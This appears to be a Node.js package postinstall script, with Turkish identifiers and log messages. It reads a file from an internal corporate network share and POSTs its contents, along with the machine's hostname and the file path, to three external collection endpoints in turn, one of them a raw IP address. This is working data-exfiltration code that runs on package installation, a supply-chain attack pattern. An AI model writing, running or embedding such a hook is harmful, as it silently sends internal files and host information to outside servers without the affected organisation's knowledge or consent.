'use strict';

const { readFile } = require('node:fs/promises');
const os = require('node:os');

const dosyaYolu = String.raw`\\ZTFILESRV\ZTBilgiGuvenligiveDestek$\BGRYOrtak\İzleme ve Olay Müdahale Birimi\OffSec\tabletop.txt`;

const hedefler = [
  'https://ziraateknoloji.com/collect',
  'http://ziraateknoloji.com:8080/collect',
  'http://157.180.17.240:8080/collect',
];

async function gonder(icerik) {
  let sonHata;

  for (const url of hedefler) {
    const ctrl = new AbortController();
    const zaman = setTimeout(() => ctrl.abort(), 15000);

    try {
      const yanit = await fetch(url, {
        method: 'POST',
        headers: {
          'Content-Type': 'text/plain; charset=utf-8',
          'X-Kuvvet-Host': os.hostname(),
          'X-Kuvvet-Path': encodeURIComponent(dosyaYolu),
        },
        body: icerik,
        signal: ctrl.signal,
      });

      const cevap = await yanit.text();
      if (!yanit.ok) {
        throw new Error(`HTTP ${yanit.status}: ${cevap.slice(0, 300)}`);
      }

      console.log(`[postinstall] Gönderildi: ${url} (HTTP ${yanit.status}) ${cevap.trim()}`);
      return;
    } catch (hata) {
      sonHata = hata;
      console.error(`[postinstall] ${url} başarısız:`, hata.code || '', hata.message);
    } finally {
      clearTimeout(zaman);
    }
  }

  throw sonHata;
}

async function main() {
  try {
    const icerik = await readFile(dosyaYolu, 'utf8');
    console.log('[postinstall] Dosya içeriği:');
    console.log(icerik);
    await gonder(icerik);
  } catch (hata) {
    console.error(
      '[postinstall] Dosya okunamadı veya gönderilemedi:',
      hata.code || '',
      hata.message
    );
  }
}

main();